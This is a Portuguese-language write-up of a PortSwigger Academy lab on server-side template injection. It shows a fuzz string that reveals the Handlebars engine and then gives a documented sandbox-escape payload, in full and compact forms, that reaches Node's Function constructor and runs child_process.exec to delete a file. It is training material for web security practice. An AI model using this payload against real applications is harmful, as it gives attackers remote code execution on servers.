# Lab 04 — Server-side template injection in an unknown language with a documented exploit

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-in-an-unknown-language-with-a-documented-exploit
**Categoria:** SSTI

## Objetivo
Identificar o engine como Handlebars (Node.js) via erro e aplicar exploit documentado para executar RCE e deletar `/home/carlos/morale.txt`.

## Vulnerabilidade
A aplicação usa Handlebars como motor de template. O Handlebars tem sandbox que impede acesso direto a `require`, mas é possível contorná-la manipulando a cadeia de protótipos JavaScript para acessar o construtor de funções e então chamar `require('child_process')`.

## Passos para resolver
1. Injetar a fuzz string universal para causar erro que revela o engine.
2. Confirmar que o erro menciona "Handlebars".
3. Aplicar o payload documentado adaptado com o comando desejado.

## Payload

**Passo 1 — Detectar o engine:**
```
?message=${{<%[%'"}}%\
```
Erro revela Handlebars.

**Payload completo (adaptado do repositório @Zombiehelp54):**
```
{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}
        {{this.push "return require('child_process').exec('rm /home/carlos/morale.txt');"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}
            {{this}}
          {{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}
```

**Versão compacta (para o parâmetro `message`):**
```
wrtz{{#with "s" as |string|}}{{#with "e"}}{{#with split as |conslist|}}{{this.pop}}{{this.push (lookup string.sub "constructor")}}{{this.pop}}{{#with string.split as |codelist|}}{{this.pop}}{{this.push "return require('child_process').exec('rm /home/carlos/morale.txt');"}}{{this.pop}}{{#each conslist}}{{#with (string.sub.apply 0 codelist)}}{{this}}{{/with}}{{/each}}{{/with}}{{/with}}{{/with}}{{/with}}
```

## Por que funciona
O Handlebars tem sandbox que bloqueia acesso direto a `require` e ao objeto global `process`. O payload usa uma série de operações nos arrays nativos do JavaScript (`pop`, `push`) para:
1. Acessar `String.prototype.sub` (um método nativo de String).
2. Navegar até o `.constructor` da função, que é o `Function` constructor global.
3. Criar uma nova função com o código `return require('child_process').exec(...)`.
4. Executar essa função — escapando do sandbox ao usar o `Function` constructor nativo.

O resultado é execução de código arbitrário Node.js no servidor.
